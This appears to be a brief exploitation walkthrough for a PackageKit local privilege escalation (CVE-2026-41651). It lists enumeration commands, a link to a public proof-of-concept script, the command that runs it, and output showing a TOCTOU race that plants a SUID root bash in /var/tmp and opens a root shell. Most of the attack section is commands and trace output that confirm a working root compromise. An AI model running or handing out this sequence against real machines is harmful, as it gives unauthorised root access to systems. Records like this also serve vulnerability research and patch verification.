# PackageKit Pack2TheRoot (CVE-2026-41651)

## Enumerate the system bus and installed package

The notes first listed system D-Bus services, then checked for PackageKit across common Linux package managers:

```bash
id
busctl --system list --no-pager 2>/dev/null
dpkg-query -W packagekit 2>/dev/null || rpm -q PackageKit 2>/dev/null || pacman -Q packagekit 2>/dev/null || apk info -v packagekit 2>/dev/null
```

`busctl` provided a system-service inventory. The package query confirmed the installed version in the successful run:

```text
uid=1000(USER) gid=1000(USER) groups=1000(USER),100(users)
packagekit  1.2.8-2ubuntu1.4
```

## Run the observed PackageKit exploit

The successful traces used the [Pack2TheRoot PoC](https://github.com/0xBlackash/CVE-2026-41651) from a local file. Its output showed a PackageKit D-Bus transaction and a `SIMULATE` to `REAL` time-of-check/time-of-use race on the same transaction:

```bash
python3 CVE-2026-41651.py
```

```text
[+] SUID drop directory: /var/tmp  (no nosuid/noexec)
[+] Package format: DEB
[*] Building test packages...
[+] Dummy pkg:   /tmp/pk-dummy-141685.deb
[+] Payload pkg: /tmp/pk-payload-141685.deb
[+] Payload installs SUID bash to: /var/tmp/.suid_bash
[*] Connecting to system D-Bus...
[*] Creating PackageKit transaction...
[*] Firing TOCTOU race (SIMULATE -> REAL on same transaction)...
[+] Confirmed: /var/tmp/.suid_bash is SUID root (mode=0o104755)
[+] Dropping to root shell via SUID bash (-p preserves effective UID=0)
.suid_bash-5.2#
```

The trace confirmed root shell access.
